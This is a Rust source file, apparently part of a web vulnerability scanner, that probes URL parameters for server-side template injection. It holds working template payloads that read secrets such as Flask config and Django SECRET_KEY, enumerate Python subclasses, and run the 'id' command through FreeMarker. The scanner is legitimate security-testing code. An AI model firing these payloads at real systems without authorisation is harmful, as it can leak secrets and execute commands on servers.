use anyhow::Result;

use super::htmlctx;
use url::Url;

use super::Scanner;
use crate::client::HttpClient;
use crate::output::{Finding, Severity};

pub struct SstiScanner;

impl SstiScanner {
    pub fn new() -> Self {
        Self
    }
}

struct SstiProbe {
    payload: &'static str,
    expected: &'static str,
    engine: &'static str,
}

// Use uncommon multiplication results to avoid false positives from page content
const SSTI_PROBES: &[SstiProbe] = &[
    SstiProbe { payload: "{{91*71}}", expected: "6461", engine: "jinja2/twig" },
    SstiProbe { payload: "{{91*'71'}}", expected: "71717171", engine: "jinja2" },
    SstiProbe { payload: "${91*71}", expected: "6461", engine: "freemarker/velocity" },
    SstiProbe { payload: "#{91*71}", expected: "6461", engine: "ruby-erb/java-el" },
    SstiProbe { payload: "<%= 91*71 %>", expected: "6461", engine: "erb/ejs" },
    SstiProbe { payload: "{91*71}", expected: "6461", engine: "smarty" },
    SstiProbe { payload: "{{=91*71}}", expected: "6461", engine: "handlebars" },
    SstiProbe { payload: "#set($x=91*71)${x}", expected: "6461", engine: "velocity" },
    SstiProbe { payload: "{{config}}", expected: "SECRET_KEY", engine: "jinja2-flask" },
    SstiProbe { payload: "{{settings.SECRET_KEY}}", expected: "", engine: "django" },
    SstiProbe { payload: "{{self}}", expected: "TemplateReference", engine: "jinja2" },
    SstiProbe { payload: "${T(java.lang.Runtime)}", expected: "java.lang.Runtime", engine: "spring-el" },
    SstiProbe { payload: "{{request.application.__globals__}}", expected: "__builtins__", engine: "jinja2-flask" },
    SstiProbe { payload: "${{<%[%'\"}}%\\.", expected: "", engine: "polyglot-error" },
];

struct RceProbe {
    payload: &'static str,
    expected: &'static str,
    engine: &'static str,
}

const RCE_PROBES: &[RceProbe] = &[
    RceProbe {
        payload: "{{''.__class__.__mro__[1].__subclasses__()}}",
        expected: "subprocess.Popen",
        engine: "jinja2",
    },
    RceProbe {
        payload: "{{''.__class__.__bases__[0].__subclasses__()}}",
        expected: "subprocess",
        engine: "jinja2",
    },
    RceProbe {
        payload: "{{cycler.__init__.__globals__.os}}",
        expected: "posix",
        engine: "jinja2",
    },
    RceProbe {
        payload: "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
        expected: "uid=",
        engine: "freemarker",
    },
];

#[async_trait::async_trait]
impl Scanner for SstiScanner {
    fn name(&self) -> &str {
        "ssti"
    }

    async fn scan(&self, client: &HttpClient, url: &str) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(_) => return Ok(findings),
        };

        let params: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        if params.is_empty() {
            return Ok(findings);
        }

        // Fetch baseline to check for pre-existing strings
        let baseline = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };

        // Deduplicate param names
        let mut seen_params = std::collections::HashSet::new();
        let unique_params: Vec<&String> = params.iter()
            .map(|(k, _)| k)
            .filter(|k| seen_params.insert(k.to_string()))
            .collect();

        for &param_name in &unique_params {
            let mut confirmed_engine: Option<String> = None;

            for probe in SSTI_PROBES {
                if probe.expected.is_empty() {
                    continue;
                }

                // Skip if the expected result already exists in baseline
                if baseline.contains(probe.expected) {
                    continue;
                }

                let test_url = replace_param(url, param_name, probe.payload);
                if let Ok(resp) = client.get(&test_url).await {
                    if let Ok(body) = resp.text().await {
                        if body.len() < 500 {
                            continue;
                        }
                        // Must contain expected result AND must NOT contain the raw payload
                        // For numeric results, check it appears as a standalone number
                        // (not embedded in a hex hash like "c764615e")
                        let has_expected = if probe.expected.chars().all(|c| c.is_ascii_digit()) {
                            has_standalone_number(&body, probe.expected)
                        } else {
                            body.contains(probe.expected)
                        };
                        // Check if expected string only appears inside URL-reflected contexts
                        // (og:url, href, action, src attributes echoing back the payload)
                        let only_url_reflected = if has_expected && !probe.expected.chars().all(|c| c.is_ascii_digit()) {
                            is_only_url_reflected(&body, probe.expected, probe.payload)
                        } else {
                            false
                        };
                        // Also verify against a fresh baseline (pages with dynamic hashes)
                        let fresh_baseline_has = if let Ok(r) = client.get(url).await {
                            if let Ok(b) = r.text().await {
                                if probe.expected.chars().all(|c| c.is_ascii_digit()) {
                                    has_standalone_number(&b, probe.expected)
                                } else {
                                    b.contains(probe.expected)
                                }
                            } else { false }
                        } else { false };
                        if has_expected && !only_url_reflected && !body.contains(probe.payload) && !fresh_baseline_has {
                            // Double-computation verification for numeric probes:
                            // test a second different math expression to rule out
                            // transient page content matching the expected number
                            let double_confirmed = if probe.expected.chars().all(|c| c.is_ascii_digit()) {
                                let verify = get_verification_probe(probe.engine);
                                if let Some((v_payload, v_expected)) = verify {
                                    let v_url = replace_param(url, param_name, v_payload);
                                    if let Ok(v_resp) = client.get(&v_url).await {
                                        if let Ok(v_body) = v_resp.text().await {
                                            has_standalone_number(&v_body, v_expected)
                                                && !baseline.contains(v_expected)
                                        } else { false }
                                    } else { false }
                                } else { true }
                            } else { true };

                            if double_confirmed {
                                confirmed_engine = Some(probe.engine.to_string());
                                findings.push(Finding {
                                    finding_type: "ssti".to_string(),
                                    severity: Severity::Critical,
                                    url: test_url,
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(probe.payload.to_string()),
                                    evidence: Some(format!(
                                        "Template engine: {} — evaluated to '{}'",
                                        probe.engine, probe.expected
                                    )),
                                    status_code: None,
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }

            // Phase 1b: polyglot error detection
            if confirmed_engine.is_none() {
                let polyglot = "${{<%[%'\"}}%\\.";
                let test_url = replace_param(url, param_name, polyglot);
                if let Ok(resp) = client.get(&test_url).await {
                    let status = resp.status().as_u16();
                    if let Ok(body) = resp.text().await {
                        let body_lower = body.to_lowercase();
                        let baseline_lower = baseline.to_lowercase();
                        let error_sigs = [
                            "template syntax error", "jinja2.exceptions",
                            "twig_error", "smarty_", "freemarker.core",
                            "velocity", "thymeleaf", "mako.exceptions",
                            "tornado.template", "django.template",
                            "expressionparser", "evaluation error",
                            "template compilation error",
                        ];
                        for sig in error_sigs {
                            if body_lower.contains(sig) && !baseline_lower.contains(sig) {
                                findings.push(Finding {
                                    finding_type: "ssti-potential".to_string(),
                                    severity: Severity::High,
                                    url: test_url.clone(),
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(polyglot.to_string()),
                                    evidence: Some(format!(
                                        "Template error triggered: '{sig}' in response"
                                    )),
                                    status_code: Some(status),
                                    extra: None,
                                });
                                confirmed_engine = Some("unknown".to_string());
                                break;
                            }
                        }
                    }
                }
            }

            // Phase 2: RCE confirmation (only if SSTI confirmed)
            if confirmed_engine.is_some() {
                for rce in RCE_PROBES {
                    let test_url = replace_param(url, param_name, rce.payload);
                    if let Ok(resp) = client.get(&test_url).await {
                        if let Ok(body) = resp.text().await {
                            if body.contains(rce.expected) && !baseline.contains(rce.expected) {
                                findings.push(Finding {
                                    finding_type: "ssti-rce".to_string(),
                                    severity: Severity::Critical,
                                    url: test_url,
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(rce.payload.to_string()),
                                    evidence: Some(format!(
                                        "RCE via {} — '{}' in response",
                                        rce.engine, rce.expected
                                    )),
                                    status_code: None,
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

fn get_verification_probe(engine: &str) -> Option<(&'static str, &'static str)> {
    match engine {
        "jinja2/twig" => Some(("{{83*59}}", "4897")),
        "jinja2" => Some(("{{83*59}}", "4897")),
        "freemarker/velocity" => Some(("${83*59}", "4897")),
        "ruby-erb/java-el" => Some(("#{83*59}", "4897")),
        "erb/ejs" => Some(("<%= 83*59 %>", "4897")),
        "smarty" => Some(("{83*59}", "4897")),
        "handlebars" => Some(("{{=83*59}}", "4897")),
        _ => None,
    }
}

fn has_standalone_number(body: &str, number: &str) -> bool {
    for (idx, _) in body.match_indices(number) {
        let before_char = if idx > 0 { body.as_bytes()[idx - 1] } else { b' ' };
        let after_idx = idx + number.len();
        let after_char = if after_idx < body.len() { body.as_bytes()[after_idx] } else { b' ' };
        // The number should NOT be surrounded by hex chars or alphanumeric chars
        let before_ok = !before_char.is_ascii_alphanumeric();
        let after_ok = !after_char.is_ascii_alphanumeric();
        if before_ok && after_ok {
            return true;
        }
    }
    false
}

fn is_only_url_reflected(body: &str, expected: &str, _payload: &str) -> bool {
    // Check if every occurrence of `expected` is adjacent to URL-encoding characters,
    // meaning it was reflected as part of a URL rather than evaluated by a template engine.
    // Pattern: %XX appears immediately before or after the expected string.
    let expected_encoded = urlencoding::encode(expected);
    // If the URL-encoded form is identical (no special chars), check for surrounding encoding
    let occurrences: Vec<usize> = body.match_indices(expected).map(|(i, _)| i).collect();
    if occurrences.is_empty() {
        return false;
    }
    for idx in &occurrences {
        let after_end = idx + expected.len();
        // Check: is there a %XX immediately before or after this occurrence?
        let has_pct_before = if *idx >= 3 {
            let pre_start = htmlctx::floor_boundary(body, *idx - 3);
            let pre = &body[pre_start..*idx];
            pre.starts_with('%') && pre[1..].chars().all(|c| c.is_ascii_hexdigit())
        } else {
            false
        };
        let has_pct_after = if after_end + 3 <= body.len()
            && body.is_char_boundary(after_end + 3)
        {
            let post = &body[after_end..after_end + 3];
            post.starts_with('%') && post[1..].chars().all(|c| c.is_ascii_hexdigit())
        } else {
            false
        };
        // Also check for partially-decoded URL context: surrounding text
        // still contains %XX sequences from the same payload reflection
        let ctx_start = htmlctx::floor_boundary(body, idx.saturating_sub(200));
        let ctx_end = htmlctx::ceil_boundary(body, (after_end + 80).min(body.len()));
        let ctx = &body[ctx_start..ctx_end];
        let in_payload_context = ctx.contains("%24%7B") || ctx.contains("%7D")
            || ctx.contains("%24") || ctx.contains("%7B");
        // Check if expected appears inside an HTML attribute (value=, href=, src=, action=)
        // which means the server reflected the input, not evaluated it
        let in_attr_value = {
            let before = &body[ctx_start..*idx];
            let before_lower = before.to_lowercase();
            (before_lower.rfind("value=").is_some()
                && before_lower.rfind("value=") > before_lower.rfind('>'))
            || (before_lower.rfind("href=").is_some()
                && before_lower.rfind("href=") > before_lower.rfind('>'))
            || (before_lower.rfind("src=").is_some()
                && before_lower.rfind("src=") > before_lower.rfind('>'))
            || (before_lower.rfind("action=").is_some()
                && before_lower.rfind("action=") > before_lower.rfind('>'))
            || (before_lower.rfind("content=").is_some()
                && before_lower.rfind("content=") > before_lower.rfind('>'))
        };
        if !has_pct_before && !has_pct_after && !in_payload_context && !in_attr_value {
            return false;
        }
    }
    // Also verify: the URL-encoded form of the expected string should NOT appear standalone
    // (we only care if the raw expected appears as part of a URL-encoded payload)
    if expected_encoded.as_ref() != expected && body.contains(expected_encoded.as_ref()) {
        return true;
    }
    true
}

fn replace_param(url: &str, param: &str, value: &str) -> String {
    if let Ok(mut parsed) = Url::parse(url) {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| {
                if k == param {
                    (k.to_string(), value.to_string())
                } else {
                    (k.to_string(), v.to_string())
                }
            })
            .collect();
        parsed.query_pairs_mut().clear();
        for (k, v) in pairs {
            parsed.query_pairs_mut().append_pair(&k, &v);
        }
        parsed.to_string()
    } else {
        url.to_string()
    }
}
